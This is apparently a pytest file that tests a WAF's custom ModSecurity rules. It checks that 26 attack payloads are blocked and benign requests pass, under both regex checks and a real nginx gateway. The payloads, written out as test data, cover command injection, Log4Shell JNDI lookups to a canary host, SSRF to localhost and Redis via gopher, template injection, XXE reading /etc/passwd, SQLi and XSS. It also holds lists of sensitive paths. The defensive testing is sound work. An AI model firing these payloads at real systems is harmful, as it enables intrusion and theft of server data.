"""v9.6.1 — RADIS's own ModSecurity rules (waf_engine/extra_rules.py): the 26 payloads that
passed the WAF attack test on 13 Nov 2026 must be blocked, the benign controls must pass.

Part 1 checks the patterns in Python; part 2 renders a bundle and runs it under REAL nginx +
ModSecurity + CRS 3.3.5 with a fake origin (skipped without them, as the other nginx tests).

    cd src && python -m pytest tests/test_waf_extra_rules961.py -q
"""
import http.client
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from waf_engine import extra_rules as XR                     # noqa: E402
from waf_engine.gateway_render import render, CATEGORY_FAMILIES, FAMILY_CATEGORY   # noqa: E402
from api.v1.waf_api import MANAGED_BASELINE                 # noqa: E402
from api.v1.waf_gateway_api import classify, GatewayEvent   # noqa: E402
from tests.nginx_harness import nginx_available, nginx_test, GATEWAY_NGINX, NODE_HTTP_89   # noqa: E402

q = lambda v: "/?q=" + urllib.parse.quote(v, safe="")   # noqa: E731
XML = "application/xml"
ATTACKS = [   # (category, name, request) — the payloads that reached the origin on allatone.info
    ("cmdi", "backtick", dict(path=q("`id`"))),
    ("cmdi", "newline injection", dict(path=q("a\nid"))),
    ("cmdi", "semicolon id", dict(path=q("; id"))),
    ("log4shell", "jndi ldap", dict(headers={"X-Api-Version": "${jndi:ldap://gl-canary.invalid/a}"})),
    ("log4shell", "jndi dns in UA", dict(headers={"User-Agent": "${jndi:dns://gl-canary.invalid/a}"})),
    ("rfi", "http include", dict(path="/?file=" + urllib.parse.quote("http://gl-canary.invalid/shell.txt", safe=""))),
    ("rfi", "protocol-relative", dict(path="/?page=" + urllib.parse.quote("//gl-canary.invalid/x", safe=""))),
    ("rfi", "protocol-relative, any parameter", dict(path="/?q=" + urllib.parse.quote("//gl-canary.invalid/x", safe=""))),
    ("sqli", "in JSON", dict(method="POST", headers={"Content-Type": "application/json"}, body=json.dumps({"q": "' OR 1=1-- -"}))),
    ("sqli", "in X-Forwarded-For", dict(headers={"X-Forwarded-For": "127.0.0.1' OR '1'='1"})),
    ("ssrf", "canary host", dict(path="/?url=" + urllib.parse.quote("http://gl-canary.invalid/", safe=""))),
    ("ssrf", "gopher redis", dict(path="/?url=" + urllib.parse.quote("gopher://127.0.0.1:6379/_INFO", safe=""))),
    ("ssrf", "localhost", dict(path="/?url=" + urllib.parse.quote("http://localhost:8080/admin", safe=""))),
    ("ssti", "erb", dict(path=q("<%= 7*7 %>"))),
    ("ssti", "jinja config", dict(path=q("{{config.items()}}"))),
    ("ssti", "class traversal", dict(path=q("{{''.__class__.__mro__}}"))),
    ("ssti", "jinja arithmetic", dict(path=q("{{7*7}}"))),
    ("xxe", "param entity canary", dict(method="POST", headers={"Content-Type": XML},
                                        body='<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % x SYSTEM "http://gl-canary.invalid/x.dtd"> %x;]><r/>')),
    ("xxe", "file read", dict(method="POST", headers={"Content-Type": XML},
                              body='<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>')),
    ("scanner", "acunetix header", dict(headers={"Acunetix-Aspect": "enabled"})),
    ("sensitive", "spring actuator env", dict(path="/actuator/env")),
    ("sensitive", "phpinfo", dict(path="/phpinfo.php")),
    ("sensitive", "server-status", dict(path="/server-status")),
    ("sensitive", "git config", dict(path="/.git/config")),
    ("xss", "in X-Forwarded-For", dict(headers={"X-Forwarded-For": "<script>alert(1)</script>"})),
]
BENIGN = [
    ("home", dict(path="/")),
    ("search", dict(path=q("red shoes size 42"))),
    ("sort by id", dict(path="/?sort=id&dir=desc")),
    ("json post", dict(method="POST", headers={"Content-Type": "application/json"}, body=json.dumps({"name": "Ravi", "qty": 3, "note": "deliver after 6pm"}))),
    ("soap post", dict(method="POST", headers={"Content-Type": "text/xml"},
                       body='<?xml version="1.0"?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><GetOrder><id>42</id></GetOrder></s:Body></s:Envelope>')),
    ("redirect param", dict(path="/?next=" + urllib.parse.quote("/account/orders?page=2", safe=""))),
    ("external url param", dict(path="/?u=" + urllib.parse.quote("https://www.example.com/page", safe=""))),
    ("forwarded for", dict(headers={"X-Forwarded-For": "203.0.113.9, 10.0.0.1"})),
    ("forwarded rfc7239", dict(headers={"Forwarded": "for=192.0.2.60;proto=http;by=203.0.113.43"})),
    ("template-like text", dict(path=q("price is {{ not set }} yet"))),
    ("mustache-ish", dict(path=q("hello {{name}}"))),
    ("price text", dict(path=q("7 * 7 = 49"))),
    ("file param with a path", dict(path="/?file=" + urllib.parse.quote("reports/2026/q3.pdf", safe=""))),
    ("page param", dict(path="/?page=3")),
    ("currency text", dict(path=q("price 49.99 USD, qty 2"))),
    ("long cookie", dict(headers={"Cookie": "session=" + "a" * 3000})),
]


# ── part 1: the patterns themselves ──────────────────────────────────────────
def _decode(kw: dict) -> list[str]:
    """every request value the gateway rules would see (decoded args, header values, body)"""
    vals = []
    p = kw.get("path", "/")
    if "?" in p:
        for k, v in urllib.parse.parse_qsl(p.split("?", 1)[1], keep_blank_values=True):
            vals += [k, v]
    for k, v in (kw.get("headers") or {}).items():
        vals.append(v)
    if kw.get("body"):
        vals.append(kw["body"])
    return vals


def _matches(rx: str, vals, flags=0) -> bool:
    return any(re.search(rx, v, flags) for v in vals)


def test_cmdi_pattern_needs_a_separator():
    assert _matches(XR.CMDI, ["`id`", "a\nid", "; id", "x | whoami", "$(uname -a)"], re.I)
    assert not _matches(XR.CMDI, ["id", "sort=id", "ls", "echo", "the id of the order", "cat food"], re.I)


def test_jndi_and_ssti_patterns():
    assert _matches(XR.JNDI, ["${jndi:ldap://x/a}", "${${env:BARFOO:-j}ndi:ldap://x}", "${lower:j}"], re.I)
    assert not _matches(XR.JNDI, ["${HOME}", "price ${amount}", "$HOME"], re.I)
    assert _matches(XR.SSTI, ["{{7*7}}", "{{config.items()}}", "{{''.__class__.__mro__}}", "<%= 7*7 %>",
                              '${"freemarker.template.utility.Execute"?new()("id")}', "#{7*7}"])
    assert not _matches(XR.SSTI, ["{{ not set }}", "hello {{name}}", "{{ user_name }}", "7 * 7 = 49", "${HOME}"])


def test_rfi_xxe_ssrf_patterns():
    assert _matches(XR.RFI_VALUE, ["http://gl-canary.invalid/shell.txt", "//gl-canary.invalid/x", "ftp://h/x"])
    assert not _matches(XR.RFI_VALUE, ["reports/2026/q3.pdf", "3", "/account/orders?page=2"])
    assert re.search(XR.INCLUDE_ARGS, "args:file") and re.search(XR.INCLUDE_ARGS, "args:data[page]")
    assert not re.search(XR.INCLUDE_ARGS, "args:next") and not re.search(XR.INCLUDE_ARGS, "args:profile")
    assert _matches(XR.XXE, ['<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', "<!ENTITY % x SYSTEM 'http://x/'>"])
    assert not _matches(XR.XXE, ['<?xml version="1.0"?><r><id>42</id></r>', "<!DOCTYPE html>"])
    assert _matches(XR.SSRF_SCHEME, ["gopher://127.0.0.1:6379/_INFO", "dict://x:11211/", "file:///etc/passwd"], re.I)
    assert not _matches(XR.SSRF_SCHEME, ["http://www.example.com/", "https://x/"], re.I)
    assert _matches(XR.SSRF_HOST, ["http://gl-canary.invalid/", "http://localhost:8080/admin", "http://169.254.169.254/latest/",
                                   "http://10.1.2.3/", "http://[::1]/", "http://2130706433/", "http://intranet/", "http://user@127.1.1.1/"], re.I)
    assert not _matches(XR.SSRF_HOST, ["https://www.example.com/page", "http://api.example.co.uk/v1", "reports/q3.pdf"], re.I)
    # v9.6.5: protocol-relative URLs to internal / reserved hosts, in any parameter - but not ordinary "//host" or "//text"
    assert _matches(XR.SSRF_HOST, ["//gl-canary.invalid/x", "//169.254.169.254/latest", "//localhost/admin", "//u@127.0.0.1:80/"], re.I)
    assert not _matches(XR.SSRF_HOST, ["//cdn.example.com/a.js", "//TODO fix", "// a comment", "//foo"], re.I)


def test_scanner_and_sensitive_patterns():
    assert _matches(XR.SCANNER_HEADERS, ["acunetix-aspect", "x-scanner", "x-netsparker-token"])
    assert not _matches(XR.SCANNER_HEADERS, ["x-requested-with", "accept", "x-forwarded-for"])
    for p in ("/actuator/env", "/phpinfo.php", "/server-status", "/.git/config", "/.env", "/wp-config.php.bak",
              "/a/b/.ds_store", "/debug/pprof/heap", "/.aws/credentials", "/backup.sql"):
        assert re.search(XR.SENSITIVE_PATH, p), p
    for p in ("/", "/index.php", "/blog/git-tips", "/env/production", "/api/status", "/products/42", "/docs/config.html"):
        assert not re.search(XR.SENSITIVE_PATH, p), p


def test_rule_files_and_ids():
    f = XR.files()
    assert set(f) == {f"modsec/glx-{c}.conf" for c in ("rce", "lfi", "ssrf", "sqli", "xss", "scanner", "protocol")}
    ids = re.findall(r"id:(\d{7})", "\n".join(f.values()))
    assert len(ids) == len(set(ids)) and all(XR.category_of(i) for i in ids)
    assert '"' not in XR.XXE and all('@rx ' not in ln or ln.count('"') % 2 == 0 for ln in "\n".join(f.values()).splitlines())
    assert XR.category_of("5100010") == "rce" and XR.category_of("5120020") == "ssrf" and XR.category_of("942100") is None
    assert XR.category_of("200002") is None and XR.id_range("ssrf") == "5120000-5129999"
    assert all(fam in FAMILY_CATEGORY for fams in CATEGORY_FAMILIES.values() for fam in fams)
    assert FAMILY_CATEGORY["glx-ssrf"] == "ssrf"


def test_classify_maps_guardlynx_ids_and_ssrf():
    ev = GatewayEvent(ts="2026-11-13T10:00:00Z", site_id=1, host="t.test", client_ip="203.0.113.5", method="GET", uri="/?url=gopher://x",
                      status=403, rules=[{"id": "5120010", "msg": "GuardLynx: SSRF"}, {"id": "949110", "msg": "score"}])
    c = classify(ev)
    assert c["kind"] == "ssrf" and c["action"] == "block" and "5120010" in c["detail"]
    ev.rules = [{"id": "5100020", "msg": "jndi"}]
    assert classify(ev)["kind"] == "rce"
    ev.rules = [{"id": "200002", "msg": "body"}]
    assert classify(ev)["kind"] == "protocol"


def _site(rules, mode="enforce", port=9):
    return {"id": 1, "name": "t", "hostname": "t.test", "mode": mode, "tls": False, "rules": rules, "routes": [],
            "default_pool_id": 1, "cert": None,
            "pools": [{"id": 1, "name": "default", "lb_method": "round_robin",
                       "servers": [{"scheme": "http", "host": "127.0.0.1", "port": port, "is_ip": True, "weight": 1, "backup": False, "enabled": True}]}]}


def _baseline(**over):
    return [{"kind": k, "name": n, "action": over.get(k, a), "enabled": True, "config": {}} for k, n, a in MANAGED_BASELINE]


def test_render_includes_the_rule_files_per_category_action():
    out = render({"sites": [_site(_baseline())], "blocklist": [], "settings": {"node_local": True}})
    f = out["files"]
    site = f["modsec/site-1.conf"]
    for cat in ("rce", "lfi", "ssrf", "sqli", "xss", "scanner", "protocol"):
        assert f"modsec/glx-{cat}.conf" in f and f"Include /etc/nginx/sentinel/modsec/glx-{cat}.conf" in site
    assert "ctl:requestBodyProcessor=JSON" in f["modsec/base.conf"] and "ctl:requestBodyProcessor=XML" in f["modsec/base.conf"]
    # the include order keeps RADIS's rules right after the category's CRS families
    order = [ln for ln in site.splitlines() if ln.startswith("Include ") and ("REQUEST-9" in ln or "glx-" in ln)]
    assert order.index(next(x for x in order if "glx-sqli" in x)) == order.index(next(x for x in order if "942" in x)) + 1
    # ssrf off → its ids are removed; no ssrf rule row at all → the default (block) applies
    out2 = render({"sites": [_site(_baseline(ssrf="off"))], "blocklist": [], "settings": {"node_local": True}})
    assert "SecRuleRemoveById 5120000-5129999" in out2["files"]["modsec/site-1.conf"]
    out3 = render({"sites": [_site([r for r in _baseline() if r["kind"] != "ssrf"])], "blocklist": [], "settings": {"node_local": True}})
    assert "SecRuleRemoveById 5120000-5129999" not in out3["files"]["modsec/site-1.conf"]
    assert "glx-ssrf.conf" in out3["files"]["modsec/site-1.conf"]
    # alert-only category: its score is measured and taken back (tx variable names without a dash)
    out4 = render({"sites": [_site(_baseline(rce="alert"))], "blocklist": [], "settings": {"node_local": True}})
    s4 = out4["files"]["modsec/site-1.conf"]
    assert "tx.snap_glx_rce" in s4 and "tx.snap_glx-rce" not in s4


@pytest.mark.skipif(not nginx_available(), reason="nginx with ModSecurity + CRS not installed")
def test_bundle_passes_nginx_t():
    out = render({"sites": [_site(_baseline())], "blocklist": [], "settings": {"node_local": True}})
    rc, msg = nginx_test(out["files"])
    assert rc == 0, msg


# ── part 2: real nginx + ModSecurity + CRS ───────────────────────────────────
class _Origin(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _ok(self):
        n = int(self.headers.get("Content-Length") or 0)
        if n:
            self.rfile.read(n)
        b = b"origin ok"
        self.send_response(200); self.send_header("Content-Type", "text/html"); self.send_header("Content-Length", str(len(b)))
        self.end_headers(); self.wfile.write(b)
    do_GET = do_POST = do_PUT = _ok

    def log_message(self, *a):
        pass


def _free():
    s = socket.socket(); s.bind(("127.0.0.1", 0)); p = s.getsockname()[1]; s.close(); return p


@pytest.fixture(scope="module")
def gateway():
    if not nginx_available():
        pytest.skip("nginx with ModSecurity + CRS not installed")
    srv = ThreadingHTTPServer(("127.0.0.1", 0), _Origin)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    port, status = _free(), _free()
    out = render({"sites": [_site(_baseline(), port=srv.server_address[1])], "blocklist": [], "settings": {"node_local": True, "listen_http": port}})
    d = tempfile.mkdtemp(prefix="gw961-")
    conf, node, logs = os.path.join(d, "sentinel"), os.path.join(d, "node"), os.path.join(d, "logs")
    for x in (conf, node, logs):
        os.makedirs(x)

    def fix(t):
        return t.replace("/etc/nginx/sentinel-node", node).replace("/etc/nginx/sentinel", conf).replace("/var/log/sentinel-waf", logs)
    for rel, c in out["files"].items():
        p = os.path.join(conf, rel); os.makedirs(os.path.dirname(p), exist_ok=True); open(p, "w").write(fix(c))
    open(os.path.join(node, "http.conf"), "w").write(NODE_HTTP_89)
    open(os.path.join(node, "acme.conf"), "w").write("proxy_pass http://127.0.0.1:9;\n")
    main = fix(open(GATEWAY_NGINX).read()).replace("/run/nginx.pid", os.path.join(d, "nginx.pid")).replace("user www-data;", "")
    main = main.replace("listen 80 default_server;", f"listen {_free()} default_server;").replace(
        "listen 443 ssl default_server;", f"listen {_free()} ssl default_server;").replace("127.0.0.1:8081", f"127.0.0.1:{status}")
    mp = os.path.join(d, "nginx.conf"); open(mp, "w").write(main)
    proc = subprocess.Popen(["nginx", "-c", mp, "-g", "daemon off;", "-e", os.path.join(logs, "e.log")], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    for _ in range(50):
        try:
            socket.create_connection(("127.0.0.1", port), timeout=0.2).close(); break
        except OSError:
            time.sleep(0.1)
    assert proc.poll() is None, proc.stderr.read().decode()
    yield {"port": port, "logs": logs}
    proc.terminate(); proc.wait(timeout=10); srv.shutdown(); shutil.rmtree(d, ignore_errors=True)


def _req(port, method="GET", path="/", headers=None, body=None):
    c = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
    h = {"Host": "t.test", "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0", **(headers or {})}
    try:
        c.request(method, path, body=body, headers=h)
        r = c.getresponse(); r.read(); return r.status
    finally:
        c.close()


def _audit(logs) -> list[tuple[str, list[str]]]:
    p = os.path.join(logs, "modsec_audit.json")
    if not os.path.exists(p):
        return []
    out = []
    for ln in open(p):
        t = json.loads(ln)["transaction"]
        out.append((t["request"]["uri"], [str(m["details"]["ruleId"]) for m in t.get("messages") or []]))
    return out


def test_attack_payloads_are_blocked(gateway):
    passed = [(c, n) for c, n, kw in ATTACKS if _req(gateway["port"], **kw) != 403]
    assert not passed, f"reached the origin: {passed}"
    time.sleep(0.5)
    hit = {rid for _, ids in _audit(gateway["logs"]) for rid in ids}
    # every RADIS rule fired at least once across the set
    for rid in ("5100010", "5100020", "5100030", "5110010", "5110020", "5120010", "5120020", "5130010", "5140010", "5150010", "5150020"):
        assert rid in hit, rid


def test_benign_requests_pass(gateway):
    blocked = [(n, code) for n, kw in BENIGN if (code := _req(gateway["port"], **kw)) != 200]
    assert not blocked, f"false positives: {blocked}"


def test_oversized_header_is_detected_as_an_alert(gateway):
    # the protocol category is alert-only in the baseline: the request passes but is logged with the rule
    assert _req(gateway["port"], path="/?big=1", headers={"X-Big": "A" * 7000}) == 200
    time.sleep(0.5)
    assert any("5160010" in ids for uri, ids in _audit(gateway["logs"]) if uri.startswith("/?big=1"))


@pytest.mark.skipif(os.getenv("WAF_IT_DB") != "1", reason="needs a scratch PostgreSQL (WAF_IT_DB=1)")
def test_existing_site_gets_the_ssrf_rule_row():
    """A site created before 9.6.1 has no ssrf rule row: the policy endpoint adds it (block, enabled) and the
    bundle renderer treats the missing row as block in the meantime."""
    import asyncio
    import uuid
    import httpx

    async def go():
        from main import app
        from auth.jwt_auth import create_access_token
        from db.db import create_db_and_tables, get_async_session
        from models.waf_model import WafSites, WafRules
        from api.v1.waf_api import baseline_rules
        from sqlalchemy import select, delete
        await create_db_and_tables()
        tag = uuid.uuid4().hex[:6]
        H = {"Authorization": f"Bearer {create_access_token({'id': 1, 'email': f'it-{tag}@bank.in', 'role': 'super_admin'})}"}
        async with get_async_session() as db:
            s = WafSites(name=f"old-{tag}", hostname=f"old-{tag}.example", mode="enforce")
            db.add(s); await db.flush()
            for r in baseline_rules(s.id):
                if r.kind != "ssrf":
                    db.add(r)
            await db.commit()
            sid = s.id
        c = httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://t/api/v1")
        try:
            r = await c.get(f"/waf/sites/{sid}/rules", headers=H)
            assert r.status_code == 200, r.text
            managed = {x["kind"]: x for x in r.json()["data"]["rules"]["managed"]}
            assert managed["ssrf"]["action"] == "block" and managed["ssrf"]["enabled"] is True
            r = await c.get(f"/waf/sites/{sid}/rules", headers=H)          # idempotent
            assert sum(1 for x in r.json()["data"]["rules"]["managed"] if x["kind"] == "ssrf") == 1
        finally:
            await c.aclose()
            async with get_async_session() as db:
                await db.execute(delete(WafRules).where(WafRules.site_id == sid))
                await db.execute(delete(WafSites).where(WafSites.id == sid))
                await db.commit()

    asyncio.run(go())
